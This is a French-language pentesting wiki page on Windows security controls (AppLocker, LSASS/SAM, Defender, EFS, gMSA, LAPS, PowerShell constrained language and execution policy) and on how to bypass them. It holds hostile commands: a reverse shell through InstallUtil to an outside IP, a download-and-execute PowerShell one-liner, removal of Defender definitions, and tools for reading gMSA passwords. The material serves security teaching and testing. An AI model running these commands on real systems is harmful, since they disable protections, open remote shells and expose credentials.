# <span class="translation-source-anchor" id="windows-security-controls"></span>Mécanismes de sécurité Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Stratégie AppLocker

Une liste blanche d’applications est une liste de logiciels ou de fichiers exécutables approuvés, autorisés à être présents et à s’exécuter sur un système. Elle vise à protéger l’environnement contre les logiciels malveillants nuisibles et les logiciels non approuvés qui ne répondent pas aux besoins spécifiques de l’organisation.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) est la **solution de liste blanche d’applications** de Microsoft et permet aux administrateurs système de contrôler **les applications et les fichiers que les utilisateurs peuvent exécuter**. Elle offre un **contrôle granulaire** des fichiers exécutables, des scripts, des fichiers d’installation Windows, des DLL, des applications empaquetées et des programmes d’installation d’applications empaquetées.\
Les organisations **bloquent souvent cmd.exe et PowerShell.exe** et l’accès en écriture à certains répertoires, **mais tout cela peut être contourné**.

### <span class="translation-source-anchor" id="check"></span>Vérifier

Vérifier quels fichiers/extensions sont sur liste noire/liste blanche :

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` évalue les fichiers candidats pour une identité donnée par rapport à une stratégie AppLocker. Testez le compte dont le jeton exécutera la charge utile, car les règles peuvent cibler des utilisateurs ou des groupes ; `Get-AppLockerFileInformation` est également utile pour examiner le chemin, le hachage et les métadonnées de l’éditeur susceptibles de correspondre aux règles.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Avant de considérer un résultat de test refusé comme un blocage effectif, vérifiez le **mode d’application effectif de cette collection de règles** ainsi que le service Identité de l’application. `AuditOnly` évalue les règles, mais autorise tout de même l’exécution, tandis que `NotConfigured` n’équivaut pas à une désactivation lorsque cette collection contient des règles.<sup>[[7]](#references)</sup> L’arrêt de `AppIDSvc` empêche l’application d’AppLocker.<sup>[[9]](#references)</sup> Ces vérifications permettent de distinguer un véritable contournement d’une stratégie qui n’a jamais bloqué le fichier.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Pour effectuer un test d’exécution contrôlé, comparez les journaux d’événements AppLocker : **8003/8006** indiquent que le fichier EXE/DLL ou le script/MSI aurait été bloqué en mode audit ; **8004/8007** indiquent qu’il a effectivement été bloqué. Testez le même type de fichier et la même identité que ceux du chemin d’exécution prévu.<sup>[[8]](#references)</sup>

Ce chemin de registre contient les configurations et les stratégies appliquées par AppLocker ; il permet d’examiner l’ensemble actuel des règles appliquées sur le système :

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Contournement

- Dossiers **inscriptibles** utiles pour contourner la stratégie AppLocker : si AppLocker autorise l’exécution de fichiers dans `C:\Windows\System32` ou `C:\Windows`, il existe des **dossiers inscriptibles** que vous pouvez utiliser pour **la contourner**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Les binaires [**« LOLBAS »**](https://lolbas-project.github.io/) généralement **fiables** peuvent également être utiles pour contourner AppLocker.
- Les **règles mal rédigées peuvent également être contournées**
  - Par exemple, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, vous pouvez créer un **`allowed`, quel que soit son emplacement** , et il sera autorisé.
  - Les organisations se concentrent souvent sur le **blocage de l’exécutable `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, mais oublient les **autres** [**emplacements des exécutables PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), tels que `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` ou `PowerShell_ISE.exe`.
- **L’application des règles aux DLL est très rarement activée** , en raison de la charge supplémentaire qu’elle peut imposer au système et des nombreux tests nécessaires pour s’assurer que rien ne sera endommagé. Ainsi, l’utilisation de **DLL comme portes dérobées aidera à contourner AppLocker**.
- Vous pouvez utiliser [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) pour **exécuter du code PowerShell** dans n’importe quel processus et contourner AppLocker. Pour plus d’informations, consultez : [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Stockage des identifiants

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Gestionnaire de comptes de sécurité (SAM)

Les identifiants locaux se trouvent dans ce fichier ; les mots de passe y sont hachés.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Autorité locale de sécurité (LSA) - LSASS

Les **identifiants** (hachés) sont **enregistrés** dans la **mémoire** de ce sous-système pour permettre l’authentification unique.\
La **LSA** administre la **politique de sécurité** locale (politique de mots de passe, autorisations des utilisateurs...), l’**authentification**, les **jetons d’accès**...\
La LSA est chargée de **vérifier** les identifiants fournis dans le fichier **SAM** (pour une ouverture de session locale) et de **communiquer** avec le **contrôleur de domaine** pour authentifier un utilisateur du domaine.

Les **identifiants** sont **enregistrés** dans le **processus LSASS** : tickets Kerberos, hachages NT et LM, mots de passe facilement déchiffrables.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Secrets LSA

La LSA peut enregistrer sur le disque certains identifiants :

- Mot de passe du compte d’ordinateur Active Directory (contrôleur de domaine inaccessible).
- Mots de passe des comptes des services Windows
- Mots de passe des tâches planifiées
- Autres (mot de passe des applications IIS...)

### NTDS.dit

Il s’agit de la base de données d’Active Directory. Elle n’est présente que sur les contrôleurs de domaine.

## <span class="translation-source-anchor" id="defender"></span>Défenseur

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) est un antivirus disponible dans Windows 10 et Windows 11, ainsi que dans certaines versions de Windows Server. Il **bloque** les outils courants de test d’intrusion tels que **`WinPEAS`**. Cependant, il existe des moyens de **contourner ces protections**.

### <span class="translation-source-anchor" id="check-1"></span>Vérifier

Pour vérifier l’**état** de **Defender** , vous pouvez exécuter l’applet de commande PS **`Get-MpComputerStatus`** (vérifiez la valeur de **`RealTimeProtectionEnabled`** pour savoir s’il est actif) :

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Pour l’énumérer, vous pouvez également exécuter :

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Système de fichiers chiffrés (EFS)

EFS protège les fichiers par chiffrement, à l’aide d’une **clé symétrique** appelée **clé de chiffrement de fichier (FEK)**. Cette clé est chiffrée avec la **clé publique** de l’utilisateur et stockée dans les métadonnées NTFS `$EFS` du fichier (`$LOGGED_UTILITY_STREAM`), et **non** dans un flux de données alternatif `$DATA` ordinaire.<sup>[[10]](#references)</sup> Lorsqu’un déchiffrement est nécessaire, la **clé privée** correspondante du certificat numérique de l’utilisateur déchiffre la FEK. Un agent de récupération de données (DRA) configuré dispose d’une copie chiffrée distincte de la FEK dans le champ de récupération des données.<sup>[[13]](#references)</sup>

Les **scénarios de déchiffrement sans intervention de l’utilisateur** comprennent :

- Lorsque des fichiers ou des dossiers sont déplacés vers un système de fichiers non EFS, tel que [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), ils sont automatiquement déchiffrés.
- Les fichiers chiffrés envoyés sur le réseau via le protocole SMB/CIFS sont déchiffrés avant leur transmission.

Cette méthode de chiffrement permet au propriétaire d’accéder **de manière transparente** aux fichiers chiffrés. Toutefois, le simple fait de modifier le mot de passe du propriétaire et de se connecter ne permet pas de les déchiffrer.

**Points essentiels** :

- EFS utilise une FEK symétrique, chiffrée avec la clé publique de l’utilisateur.
- Le déchiffrement utilise la clé privée de l’utilisateur pour accéder à la FEK.
- Le déchiffrement automatique se produit dans certaines conditions, par exemple lors d’une copie vers FAT32 ou d’une transmission sur le réseau.
- Le propriétaire peut accéder aux fichiers chiffrés sans étapes supplémentaires.

### <span class="translation-source-anchor" id="check-efs-info"></span>Vérifier les informations EFS

Ne déduisez pas l’utilisation d’EFS à partir de `%APPDATA%\Microsoft\Protect` : ce dossier contient les clés principales DPAPI utilisées par de nombreuses fonctionnalités de Windows.<sup>[[19]](#references)</sup> À la place, examinez un fichier chiffré avec `cipher /c "C:\path\file"` pour répertorier les certificats de l’utilisateur et de récupération. `cipher /e` et `cipher /d` chiffrent et déchiffrent les fichiers pour un principal disposant de la clé privée correspondante.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Déchiffrer des fichiers EFS

Si `cipher /c` répertorie un certificat de récupération et que vous disposez de sa **clé privée DRA correspondante** dans un fichier PFX, importez ce fichier PFX dans le magasin de certificats de l’utilisateur actuel, puis déchiffrez le fichier.<sup>[[11]](#references)[[12]](#references)</sup> Un certificat DRA nouvellement généré ne peut pas déchiffrer les anciens fichiers : sa clé publique doit déjà avoir été incluse lors du chiffrement du fichier. Les autorisations ACL NTFS ou la simple réinitialisation du mot de passe du compte ne fournissent pas la clé privée requise.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Être l’autorité système

Cette approche nécessite que l’**utilisateur victime** **exécute** un **processus** sur l’hôte. Dans ce cas, à partir d’une session `meterpreter`, vous pouvez usurper le jeton de processus de l’utilisateur (`impersonate_token` depuis `incognito`). Vous pouvez également `migrate` vers le processus de l’utilisateur.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Connaître le mot de passe de l’utilisateur

Mimikatz peut importer le certificat et la clé privée de l’utilisateur, puis les utiliser pour déchiffrer les fichiers protégés par EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Comptes de service gérés de groupe (gMSA)

Microsoft a développé les **comptes de service gérés de groupe (gMSA)** pour simplifier la gestion des comptes de service dans les infrastructures informatiques. Contrairement aux comptes de service traditionnels, pour lesquels le paramètre « **Le mot de passe n’expire jamais** » est souvent activé, les gMSA offrent une solution plus sécurisée et plus facile à gérer :

- **Gestion automatique des mots de passe** : les gMSA utilisent un mot de passe complexe de 240 octets, qui est généralement renouvelé tous les 30 jours. Les contrôleurs de domaine le dérivent à partir du matériel de clé KDS, ce qui élimine les mises à jour manuelles du mot de passe.<sup>[[16]](#references)[[20]](#references)</sup>
- **Sécurité renforcée** : ces comptes ne peuvent pas être verrouillés et ne peuvent pas être utilisés pour des ouvertures de session interactives, ce qui renforce leur sécurité.
- **Prise en charge de plusieurs hôtes** : les gMSA peuvent être partagés entre plusieurs hôtes, ce qui les rend idéaux pour les services exécutés sur plusieurs serveurs.
- **Prise en charge des tâches planifiées** : contrairement aux comptes de service gérés, les gMSA permettent d’exécuter des tâches planifiées.
- **Gestion simplifiée des SPN** : le système met automatiquement à jour le nom de principal de service (SPN) lorsque les détails sAMaccount ou le nom DNS de l’ordinateur changent, ce qui simplifie la gestion des SPN.

Un contrôleur de domaine construit à la lecture l’attribut LDAP _**msDS-ManagedPassword**_ à partir du matériel de mot de passe dérivé de KDS ; cette valeur n’est pas un mot de passe stocké indépendamment. Il change généralement tous les 30 jours.<sup>[[20]](#references)</sup> Le [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) renvoyé **n’est pas un mot de passe chiffré** : son champ `CurrentPassword` contient le mot de passe en clair.<sup>[[14]](#references)</sup> L’accès est vérifié à l’aide de `msDS-GroupMSAMembership` ; tout principal auquel des droits de récupération ont été accordés est donc concerné, et pas seulement les administrateurs ou les hôtes de service.<sup>[[15]](#references)</sup> La connexion LDAP doit assurer la confidentialité, par exemple au moyen de LDAPS ou du scellement SASL.<sup>[[20]](#references)</sup>

Pour la dérivation hors ligne du mot de passe après l’exposition de la clé racine KDS, consultez [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Vous pouvez lire ce mot de passe avec [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader) :

```
/GMSAPasswordReader --AccountName jkohler
```

[**Pour en savoir plus, consultez cet article**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Consultez également cette [page Web](https://cube0x0.github.io/Relaying-for-gMSA/) qui explique comment effectuer une **attaque par relais NTLM** pour **lire** le **mot de passe** du **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Lors de l’énumération, distinguez **l’ancien Microsoft LAPS** de l’implémentation native de **Windows LAPS** . Windows LAPS a été lancé dans les mises à jour Windows du 11 avril 2023 et peut sauvegarder le mot de passe d’un administrateur local géré dans **Windows Server Active Directory** ou **Microsoft Entra ID**. Dans les déploiements adossés à AD, il peut également chiffrer les mots de passe, conserver un historique des mots de passe chiffrés et gérer le mot de passe DSRM d’un contrôleur de domaine. Le MSI hérité téléchargeable est obsolète dans les versions récentes de Windows, bien que Windows LAPS puisse fonctionner en mode d’émulation hérité.<sup>[[6]](#references)</sup>

Comme Microsoft LAPS hérité et Windows LAPS sont des implémentations distinctes, identifiez celle qui est déployée avant d’appliquer des attaques propres aux attributs ou aux applets de commande. La page liée couvre la découverte, l’énumération des ACL, la récupération, la modification de l’expiration et la récupération hors ligne, sans reproduire ces procédures ici.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Mode de langage restreint de PowerShell

Le [**mode de langage restreint**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) de PowerShell **limite de nombreuses fonctionnalités** nécessaires pour utiliser efficacement PowerShell, notamment en bloquant les objets COM, en n’autorisant que les types .NET approuvés, les flux de travail basés sur XAML, les classes PowerShell, et bien plus encore.

### <span class="translation-source-anchor" id="check-2"></span>**Vérifier**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Contournement

`powershell.exe -Version 2` constituait une rétrogradation héritée uniquement sur les hôtes où le moteur PowerShell 2 facultatif était installé. Il n’est plus inclus dans les versions mises à jour de Windows 11 24H2 ou Windows Server 2025 ; ne le considérez pas comme un contournement actuel du CLM.<sup>[[17]](#references)</sup> Sous contrôle des applications, PowerShell exécute le code non approuvé en mode Langage restreint, tandis que les scripts approuvés par la stratégie peuvent s’exécuter en mode Langage complet.<sup>[[18]](#references)</sup>

Pour les anciennes configurations, vous pouvez utiliser [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Pour le compiler, vous devrez peut-être** **** _**Ajouter une référence**_ -> _Parcourir_ ->_Parcourir_ -> ajouter `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` et **modifier le projet pour utiliser .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Contournement direct :

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversé :

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Vous pouvez utiliser [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) pour **exécuter du code PowerShell** dans n’importe quel processus et contourner le mode restreint. Pour plus d’informations, consultez : [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Stratégie d’exécution PowerShell

Par défaut, elle est définie sur **Restricted.** Principales façons de contourner cette stratégie :<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Vous en trouverez davantage [ici](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interface du fournisseur de support de sécurité (SSPI)

Il s’agit de l’API qui peut être utilisée pour authentifier les utilisateurs.

La SSPI se charge de trouver le protocole adapté aux deux machines qui souhaitent communiquer. La méthode privilégiée est Kerberos. La SSPI négocie ensuite le protocole d’authentification à utiliser ; ces protocoles d’authentification sont appelés fournisseurs de support de sécurité (SSP), se trouvent sur chaque machine Windows sous la forme d’une DLL, et les deux machines doivent prendre en charge le même fournisseur pour pouvoir communiquer.

### <span class="translation-source-anchor" id="main-ssps"></span>Principaux SSP

- **Kerberos** : le choix privilégié
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** et **NTLMv2** : pour des raisons de compatibilité
  - %windir%\Windows\System32\msv1_0.dll
- **Digest** : serveurs web et LDAP, mot de passe sous forme de hachage MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel** : SSL et TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate** : utilisé pour négocier le protocole à employer (Kerberos ou NTLM, Kerberos étant le choix par défaut)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>La négociation peut proposer plusieurs méthodes ou une seule.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Contrôle de compte d’utilisateur

[Le contrôle de compte d’utilisateur (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) est une fonctionnalité qui permet d’afficher une **demande de consentement pour les actions nécessitant des privilèges élevés**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Contourner AppLocker et le mode de langage contraint de PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Comment déchiffrer des fichiers EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Relais pour gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 façons de contourner la stratégie d’exécution de PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Utiliser les applets de commande Windows PowerShell d’AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Présentation de Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Utiliser les règles AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Utiliser l’Observateur d’événements avec AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Processus et interactions d’AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Flux de fichiers (systèmes de fichiers locaux)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Commande Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Commande Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Sauvegarder la clé privée EFS de l’agent de récupération](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Attribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Comptes de service gérés de groupe sécurisés](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Fonctionnalités supprimées de Windows client](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Utiliser le contrôle des applications pour sécuriser PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Événement 4693 et clés principales DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Construction de msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
